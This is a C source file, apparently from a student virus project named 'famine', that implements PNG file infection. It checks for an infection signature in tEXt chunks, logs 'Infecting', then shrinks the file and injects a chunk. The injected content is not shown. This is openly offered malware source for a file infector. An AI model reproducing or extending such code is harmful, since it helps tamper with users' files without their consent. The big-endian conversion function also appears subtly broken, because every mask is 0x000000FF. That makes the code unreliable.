
#include "includes/png.h"
#include "includes/famine.h"
#include "includes/files/file.h"
#include "includes/linked_list.h"
#include "includes/logger.h"
#include "includes/types.h"

#include <stdio.h>
#include <string.h>
#include <stdlib.h>

inline u32_t	u32FromBigEldian(const u8_t data[4])
{
	return ((data[0] << 24) | (data[1] << 16) | (data[2] << 8) | data[3]);
}

inline u32_t	u32ToBigEldian(const u8_t data[4])
{
	u32_t	value = (data[3] << 24) | (data[2] << 16) | (data[1] << 8) | data[0];
	return (((value & 0x000000FFu) << 24) | ((value & 0x000000FFu) << 8) | ((value & 0x000000FFu) >> 8) | ((value & 0x000000FFu) >> 24));
}

static bool	alreadyInfect(t_png *png)
{
	for (t_ll *node = png->chunk ; node ; node = node->next)
	{
		if (strcmp(((t_chunk *)node->data)->type, "tEXt") == 0)
		{
			if (strcmp(((t_chunk *)node->data)->text_data->explain, SIGNATURE) == 0)
				return (true);
		}
	}
	return (false);
}

static void	destroyChunkData(void *data)
{
	t_chunk	*ch = data;

	if (!ch)
		return;
	if (ch->text_data)
	{
		if (ch->text_data->explain)
			free(ch->text_data->explain);
		if (ch->text_data->keyword)
			free(ch->text_data->keyword);
	}
	free(data);
}

void	infectPNG(t_file *file)
{
	if (!file || !file->info)
		return;

	// Skip the PNG signature
	if (fseek(file->stream, 8, SEEK_SET) == -1)
		goto epilogue;
	if (!extractPNGChunk(file->stream, file->info))
		goto epilogue;
	if (alreadyInfect(file->info))
		goto epilogue;
	writeLog(craftLog("Infecting %s", file->filepath), LOG_INFO);
	if (!shrinkFile(file->stream, file->info))
		goto epilogue;
	if (!injectChunk(file->stream, file->info))
		goto epilogue;
	epilogue:
	if (((t_png *)file->info)->chunk)
		destroyListWFunction(&((t_png *)file->info)->chunk, destroyChunkData);
	return;
}
